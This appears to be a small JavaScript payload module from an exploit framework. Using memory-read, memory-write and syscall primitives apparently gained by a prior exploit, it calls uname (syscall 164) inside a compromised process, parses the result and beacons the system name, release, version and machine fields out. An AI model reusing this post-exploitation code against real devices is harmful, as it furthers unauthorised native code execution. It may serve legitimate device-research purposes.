// probe240 — uname(164): struct utsname (5 x 256 bytes).
globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = true;
let ub = 0;
function poc_prepare() {
  ub = malloc(0x500);
  for (let i = 0; i < 0x500; i++) write8(ub + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const T = native_context.targets;
  return [{ rax: 164, address: T.syscall_wrapper, args: [ub, 0, 0, 0, 0, 0], tag: 'uname' }];
}
function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const field = (off) => {
    let s = '';
    for (let i = 0; i < 0x40; i++) {
      const c = stage_view.getUint8(ub - base + off + i);
      if (c === 0) break;
      s += c >= 32 && c < 127 ? String.fromCharCode(c) : '.';
    }
    return s;
  };
  beacon('P240', `sys=${field(0)}|rel=${field(0x200)}|ver=${field(0x300)}|mach=${field(0x400)}`);
}
